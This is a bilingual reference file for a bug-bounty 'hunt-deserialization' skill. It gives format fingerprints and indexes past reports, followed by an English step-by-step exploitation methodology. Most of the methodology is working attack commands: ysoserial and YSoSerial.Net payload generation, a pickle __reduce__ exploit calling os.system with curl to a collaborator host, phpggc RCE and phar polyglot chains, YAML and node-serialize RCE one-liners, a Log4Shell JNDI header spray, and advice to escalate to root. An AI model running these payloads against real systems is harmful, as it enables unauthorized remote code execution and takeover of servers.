# hunt-deserialization · 参考

真实报告源自本仓库第二轮高价值案例（value_score≥8）。`<OAST>` 换成你的带外域名。

## 格式指纹（先定位落点语言/格式）

| 语言/格式 | 指纹（值的开头/特征） |
|---|---|
| PHP `serialize()` | `O:<n>:"Class"`、`a:<n>:{`、`s:<n>:"` |
| PHP `phar` | 文件含 `__HALT_COMPILER();`、`phar://` 触发 |
| Java | base64 `rO0AB...`（0xAC 0xED 0x00 0x05）、`ObjectInputStream` |
| Python pickle | base64 常见 `gASV`/`gAJ`、opcode `c__main__` |
| .NET | base64 `AAEAAAD/////`（BinaryFormatter）、`__VIEWSTATE`、`ViewState` |
| Ruby Marshal | base64 `BAh`（`\x04\x08`）；cookie 常见 |
| YAML | `!ruby/object:`、`!!python/object`、`--- ` |
| JSON w/ type | `{"@type":...}`（fastjson/Jackson polymorphic） |

## Bypasses / gadget 入口

### PHP
- `unserialize()` 处理 cookie/token → POP chain 触发 `__wakeup`/`__destruct`/`__toString`（#134321 Ruby 类比、#2248328 Monolog 链、#358570 类型混淆）。
- **phar://**：文件操作函数（`file_exists`/`getimagesize`）遇 `phar://` 触发反序列化，绕上传/长度限制（#410212）。
- 对象注入 → `__toString` 触发 XXE/SSRF/pickle 链（#415501、#416004、#415222）。
- `unserialize()` 未初始化内存/整数溢出 → 内存破坏（#195950、#73244）。

### Ruby
- 已知 `secret_key_base` 签名恶意 cookie → Marshal 还原 → RCE（#134321）。
- `ActiveSupport::MessageVerifier`/`MessageEncryptor` Marshal（#473888）。
- `to_s.bytesize` 差 + Redis 协议注入拼 gadget（#1679624）。

### Python
- `pickle.loads` 内部 API/导入触发命令（#415137、#416004 pickle 链）。

### Java / .NET / YAML
- Java `ObjectInputStream` + ysoserial gadget（CommonsCollections 等）。
- .NET `BinaryFormatter`/`__VIEWSTATE`（无 MAC 或已知 MachineKey）。
- YAML `!ruby/object:` / `!!python/object`（#1663299）。

## Detection Patterns（怎么判，而非猜）

- **格式指纹命中**：值 base64 解码后出现上表特征 = 疑似序列化落点。
- **带外命中**：phar/URI gadget 触发对目标外呼 OAST = 反序列化可达（最硬）。
- **类名报错**：篡改后报错泄露 `unserialize()`/`Class not found`/`ObjectInputStream` = 命中反序列化路径。
- **时延**：某些 gadget（正则/递归）造成可测时延。
- **长度/魔改敏感**：改一个字节即报解析错，说明确在被反序列化。

## Real Reports（复现索引）

| 语言/向量 | 报告 |
|---|---|
| PHP phar | 410212 |
| PHP 对象注入链 | 415501 / 416004 / 415222 / 358570 |
| PHP unserialize 内存 | 195950 / 73244 / 195586 |
| Ruby cookie/Marshal | 134321 / 473888 / 1679624 |
| .NET/WordPress 链 | 2248328 |
| YAML | 1663299 |

hunt 顺序：先格式指纹定位语言 → 该语言的最小带外 gadget 探可达（phar/URI）→ 授权后再上完整 RCE gadget。

## 更多真实案例（第三轮单例补充）

（来自第二轮单例、第三轮语义路由归入本类；仅列此前未收录的报告，作案例索引）

- **反序列化**
  - #55029 PHP unserialize 中 DateTimeZone 对象的 use-after-free 漏洞
  - #73257 YAML解析器中的!php/object标签触发反序列化
  - #2334460 绕过反序列化保护配置（enable_xcom_pickling=False）实现RCE
  - #146233 PHP GC算法UAF导致反序列化RCE
  - #350401 Node.js 反序列化中利用 IIFE 和全局对象访问执行任意代码
  - #1702859 Ruby JSON.load 反序列化导致 ReDoS 或意外对象
  - #274990 绕过Psych.safe_load通过YAML到Marshal转换实现RCE
  - #1529790 通过Kafka Connect的JAAS配置触发JNDI注入实现RCE
- **反序列化RCE**
  - #407552 反序列化 gadget 链构造实现 RCE
  - #410882 phar 反序列化通过 getimagesize 触发实现未认证 RCE
- **反序列化+XXE**
  - #416123 PHP反序列化触发XXE读取文件并泄露API令牌
- **会话注入**
  - #159946 PHP 会话数据注入
- **反序列化文件操作**
  - #921288 PHAR 反序列化触发任意文件删除

<!-- supplementary-reference:start -->

---

## 补充参考资料

> 本节参考正文按 MIT 许可提供，保留 Copyright (c) 2026 galact-byte；完整许可见 `licenses/Security-Skills-MIT.txt`。本节经过标题与引用适配，不改变其他内容的许可。

### 来源 SKILL.md 正文

## HUNT-DESERIALIZATION — Insecure Deserialization

### Crown Jewel Targets

Deserialization bugs are almost always Critical — they lead directly to RCE without prerequisite conditions.

**Highest-value chains:**
- **Java ysoserial gadget chains** — CommonsCollections, Spring, JNDI, Groovy gadgets → full OS command execution
- **PHP Object Injection** — `__wakeup` / `__destruct` magic methods → file write / RCE
- **Python pickle** — `pickle.loads(attacker_data)` → `__reduce__` → `os.system('id')`
- **.NET BinaryFormatter** — TypeConfuseDelegate gadget chain → RCE
- **Ruby Marshal.load** — Gem::Requirement, Gem::Installer gadgets → RCE
- **JNDI injection** — Log4Shell pattern: `${jndi:ldap://attacker/a}` → class load → RCE

---

### Attack Surface Signals

#### Detection Patterns
```bash
# Java serialized objects start with AC ED 00 05 (hex) or rO0A (base64)
echo "rO0ABXQ=" | base64 -d | xxd | head -1  # shows: ac ed 00 05

# PHP serialization: O:8:"stdClass":0:{}
# Python pickle: starts with \x80\x04 (protocol 4) or \x80\x02

# Apache Shiro: rememberMe cookie present
curl -sI https://$TARGET/ | grep -i "Set-Cookie.*rememberMe"

# Log4j: test user-controlled fields for JNDI interpolation
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/a}' https://$TARGET/
```

#### Header / Cookie Signals
```
Content-Type: application/x-java-serialized-object
Cookie containing rO0= prefix (Java base64 serialized)
Cookie: rememberMe= (Apache Shiro)
Cookie: _VIEWSTATE (ASP.NET ViewState without encryption)
Endpoints: /remoting/, /invoker/, /jmx-console/, /wls-wsat/
```

---

### Step-by-Step Hunting Methodology

#### Phase 1 — Java Deserialization (ysoserial)
```bash
# Install ysoserial
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar

# Generate OOB detection payload
java -jar ysoserial-all.jar CommonsCollections6 \
  'curl http://COLLAB_HOST/ysoserial' | base64 -w0

# Send as body or cookie
java -jar ysoserial-all.jar CommonsCollections6 'id > /tmp/pwned' | base64 | \
  curl -s https://$TARGET/wls-wsat/CoordinatorPortType \
    -H "Content-Type: application/x-java-serialized-object" \
    --data-binary @-

# Apache Shiro exploit (default AES key)
python3 shiro_exploit.py -u https://$TARGET/ -c "id"
```

#### Phase 2 — PHP Object Injection
```bash
# Find unserialize() calls in source
grep -r "unserialize(" --include="*.php" .

# Inject test: O:8:"stdClass":1:{s:4:"test";s:5:"value";}
# Send in cookie, POST param, or hidden form field
# If error changes → deserialization confirmed

# Craft gadget chain using phpggc
git clone https://github.com/ambionics/phpggc
php phpggc -l  # list chains
php phpggc Laravel/RCE5 system id | base64
```

#### Phase 3 — Python Pickle
```bash
# Generate OOB payload
python3 -c "
import pickle, os, base64
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
"

# Send as cookie or POST body
curl -s https://$TARGET/api/load-model \
  -H "Content-Type: application/octet-stream" \
  --data-binary @payload.pkl
```

#### Phase 3b — PHP phar://, Python YAML, Node deserialization
- **PHP phar:// (no `unserialize()` call)** — any filesystem function (`file_exists`/`fopen`/`getimagesize`) on a `phar://` path deserializes the archive metadata -> object injection with zero `unserialize()` in code.
  ```bash
  phpggc -p phar -o poly.jpg Monolog/RCE1 system id   # valid-image + phar polyglot
  # then reach  phar://uploads/poly.jpg/x  via any fs call
  ```
- **Python `yaml.load()` (CVE-2017-18342)** — pre-5.1 default-unsafe:
  `!!python/object/apply:os.system ['curl http://$COLLAB/yaml']`
- **Node `node-serialize` (CVE-2017-5941)** — IIFE marker in any field passed to `unserialize()`:
  `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://$COLLAB/node')}()"}`

#### Phase 4 — .NET ViewState
```bash
# Check if ViewState is unsigned (MAC disabled)
# Look for __VIEWSTATE in HTML source without __VIEWSTATEMAC

# YSoSerial.Net
dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" -o base64
```

#### Phase 5 — Log4Shell / JNDI
```bash
# Test all user-controlled inputs
COLLAB="COLLAB_HOST"
for HEADER in "User-Agent" "X-Forwarded-For" "Referer" "X-Api-Version" "Accept-Language"; do
  curl -s https://$TARGET/ -H "$HEADER: \${jndi:dns://$COLLAB/$HEADER}" &
done

# Test POST body fields
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"username\": \"\${jndi:ldap://$COLLAB/a}\"}"
```

#### Phase 6 — Ruby Marshal
```bash
# Look for Marshal.load in source
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .

# Gem::Requirement gadget chain via marshalable objects
# Use ruby-advisory-db gadgets
```

---

### Chain Table

| Deserialization signal | Chain to | Impact |
|-----------------------|----------|--------|
| Any deser RCE | /etc/passwd + id output | Prove arbitrary command execution |
| RCE as low-privilege user | Find SUID binaries / sudo rules | Privilege escalation → root |
| Blind RCE (OOB callback) | DNS callback → confirm exec | Sufficient for Critical PoC |
| Log4Shell | LDAP → JNDI → class load | Full RCE on JVM process |

---

### Automation
```bash
# OOB listener
interactsh-client -v -n 5

# JNDI exploit kit
git clone https://github.com/pimps/JNDI-Exploit-Kit
```

---

### Validation

✅ DNS/HTTP callback from COLLAB host: blind deserialization confirmed
✅ Command output in response: full RCE confirmed

**Severity:** Almost always **Critical** — RCE with server process privileges.

<!-- supplementary-reference:end -->
